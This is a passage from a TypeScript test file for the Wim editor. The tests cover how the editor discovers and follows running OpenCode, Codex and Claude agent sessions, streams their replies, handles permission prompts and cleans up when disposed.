    assert.equal(h.app.editor.buffer.text(), 'edit');
});

test('a slow agent lookup cannot open sessions after disposal', async () => {
    let finish!: (value: PastSession[]) => void;
    class Slow extends FakeBackend {
        override readonly id = 'slow';
        runningSessions() { return new Promise<PastSession[]>(resolve => { finish = resolve; }); }
    }
    const backend = new Slow();
    const h = harness(undefined, [backend]);
    await settle();
    h.app.dispose();
    finish([{ id: 'old', title: 'old', modified: 123 }]);
    await settle();
    assert.equal(h.app.agents.sessions.length, 0);
    assert.equal(backend.queries.length, 0);
});

test('OpenCode attaches to an existing project turn and handles mid-stream deltas and completion', async () => {
    const { Channel } = await import('../src/agent/session');
    const events = new Channel<object>();
    let removed = false;
    const host = {
        session: {
            active: async () => Object.fromEntries(['live', 'child', 'other'].map(id => [id, { type: 'running' }])),
            get: async ({ sessionID: id }: { sessionID: string }) => ({
                id, location: { directory: id === 'other' ? '/elsewhere' : process.cwd() },
                parentID: id === 'child' ? 'live' : undefined,
            }),
            remove: async () => { removed = true; },
        },
        message: { list: async () => ({ data: [{ type: 'user', text: 'in progress' }] }) },
        event: { subscribe: () => events },
    };
    const h = harness(undefined, [new OpenCodeBackend(async () => host)]);
    try {
        await settle();
        assert.deepEqual(h.app.agents.sessions.map(s => s.id), ['live']);
        assert.match(h.text(), /in progress/);
        events.push({ type: 'session.text.delta', data: { sessionID: 'live', delta: 'incoming text' } });
        await settle();
        assert.match(h.text(), /incoming text/);
        events.push({ type: 'session.text.ended', data: { sessionID: 'live', text: 'complete answer' } });
        events.push({ type: 'session.execution.succeeded', data: { sessionID: 'live' } });
        await settle();
        assert.match(h.text(), /complete answer/);
        assert.equal(h.app.agents.session?.running, false);
    } finally {
        h.app.dispose();
        events.end();
    }
    assert.equal(removed, false);
});

async function eventually(check: () => boolean): Promise<void> {
    for (let i = 0; i < 150; i++) {
        if (check()) return;
        await new Promise(resolve => setTimeout(resolve, 10));
    }
    assert.fail('Timed out waiting for agent updates');
}

test('a new editor follows the original Wim query, including pending prompts and later replies', async t => {
    const dir = tempDir('live-links');
    const host = new WindowSession(new AgentLinks(0, dir));
    await host.listen(() => assert.fail('should not take over the window'));
    const original = harness(undefined, [], {}, undefined, host.links);
    t.after(() => {
        original.app.dispose();
        host.stopListening();
        fs.rmSync(dir, { recursive: true, force: true });
    });
    const q = await chat(original, 'before reopening');
    const permission = q.ask('Bash', { command: 'pwd' });
    const links = new AgentLinks(0, dir);
    await links.discover('/unrelated', () => assert.fail('wrong project'));
    const next = harness(undefined, [], {}, undefined, links);
    t.after(() => next.app.dispose());
    await eventually(() => !!next.app.agents.session?.prompt && next.text().includes('pwd'));
    assert.equal(next.backend.queries.length, 0);
    assert.equal(next.app.agents.active, false, 'only the owner keeps a background editor');
    next.send({ t: 'command', name: 'agents' });
    next.type('1');
    assert.equal((await permission)?.behavior, 'allow');
    for (const event of streamText('from the original process')) q.emit(event);
    await eventually(() => next.text().includes('from the original process'));
    q.emit(text('completed'));
    q.emit(result());
    await eventually(() => !next.app.agents.session?.running && next.text().includes('completed'));
    next.app.agents.session!.send('follow up');
    await eventually(() => q.sent.includes('follow up'));
    next.app.dispose();
    assert.equal(q.closed, false);
    assert.equal(original.backend.queries.length, 1);
});

test('Codex follows complete records from an open project rollout until the turn ends', async t => {
    const dir = tempDir('rollout');
    const file = path.join(dir, 'rollout-test.jsonl');
    t.after(() => fs.rmSync(dir, { recursive: true }));
    const event = (type: string, data = {}) => JSON.stringify({ type: 'event_msg', payload: { type, ...data } }) + '\n';
    fs.writeFileSync(file, JSON.stringify({ type: 'session_meta', payload: { id: 'c1', cwd: dir } }) + '\n' +
        event('task_started') + event('item_completed', { item: { type: 'UserMessage', content: [{ text: 'hello' }] } }));
    assert.equal(await codexRollout(file, process.pid, '/elsewhere'), undefined);
    const running = await codexRollout(file, process.pid, dir);
    assert.equal(running?.title, 'hello');
    const iterator = running!.follow!(new AbortController().signal)[Symbol.asyncIterator]();
    assert.equal((await iterator.next()).value.length, 1);
    const reply = event('agent_message', { message: 'live answer' });
    fs.appendFileSync(file, reply.slice(0, 10));
    const next = iterator.next();
    await new Promise(resolve => setTimeout(resolve, 600));
    fs.appendFileSync(file, reply.slice(10) + event('task_complete'));
    assert.deepEqual((await next).value[1].message, { content: 'live answer' });
    assert.equal((await iterator.next()).done, true);
    assert.equal(await codexRollout(file, process.pid, dir), undefined);
});

test('dashboard project selection discovers running sessions even if the live registry fails', async t => {
    const cwd = process.cwd();
    const dir = tempDir('running-project');
    const recents = new MemoryRecentProjects();
    recents.add(dir);
    const lookups: string[] = [];
    class Running extends FakeBackend {
        async runningSessions(folder: string) {
            lookups.push(folder);
            return [{ id: 'active', title: 'already here', modified: 1 }];
        }
    }
    const backend = new Running();
    const links = new AgentLinks();
    links.discover = async () => { throw new Error('Live registry unavailable'); };
    const config = defaultConfig();
    config.claude.enabled = true;
    const app = new WimApp({
        icons: false, clipboard: new MemoryClipboard(), servers: [], agents: backend, config,
        recentProjects: recents, agentLinks: links, onFrame: () => {}, onQuit: () => {},
    });
    t.after(() => {
        app.dispose();
        process.chdir(cwd);
        fs.rmSync(dir, { recursive: true });
    });
    await settle();
    assert.deepEqual(lookups, []);
    app.handleMessage({ t: 'resize', width: 1400, height: 800, charW: 10, lineH: 20 });
    for (const key of ['Down', 'Enter']) app.handleMessage({ t: 'key', key, ctrl: false, alt: false });
    await settle();
    assert.equal(app.dashboard, undefined);
    assert.equal(process.cwd(), dir);
    assert.deepEqual(lookups, [dir]);
    assert.equal(backend.last.opts.cwd, dir);
    assert.equal(backend.last.opts.resume, 'active');
    assert.equal(app.agents.session?.running, true);
});

test('Claude follows an active local turn and skips idle and unrelated records', async t => {
    const dir = tempDir('claude-sessions');
    t.after(() => fs.rmSync(dir, { recursive: true }));
    const backend = new FakeBackend();
    for (const [index, id] of ['live', 'idle', 'other'].entries()) {
        fs.writeFileSync(path.join(dir, index + '.json'), JSON.stringify({
            sessionId: id, pid: process.pid, cwd: id === 'other' ? '/elsewhere' : dir,
        }));
        backend.histories[id] = [{
            type: id === 'idle' ? 'assistant' : 'user', message: { content: 'first' }, parentToolUseId: null,
        }];
    }
    const sessions = await claudeSessions(dir, backend, dir);
    assert.deepEqual(sessions.map(s => s.id), ['live']);
    const iterator = sessions[0].follow!(new AbortController().signal)[Symbol.asyncIterator]();
    assert.equal((await iterator.next()).value.length, 1);
    backend.histories.live.push({ type: 'assistant', message: { content: 'done' }, parentToolUseId: null });
    assert.equal((await iterator.next()).value.length, 2);
    assert.equal((await iterator.next()).done, true);
});

test('an unreachable live session does not prevent opening a project', async t => {
    const dir = tempDir('stale-agent');
    t.after(() => fs.rmSync(dir, { recursive: true }));
    const host = new WindowSession();
    const { port } = await host.listen(() => '');
    host.stopListening();
    const stale = { token: 'old', port, pid: process.pid, cwd: process.cwd(), backend: 'claude' };
    fs.writeFileSync(path.join(dir, 'old.json'), JSON.stringify(stale));
    await new AgentLinks(0, dir).discover(process.cwd(), () => assert.fail('stale session'));
});
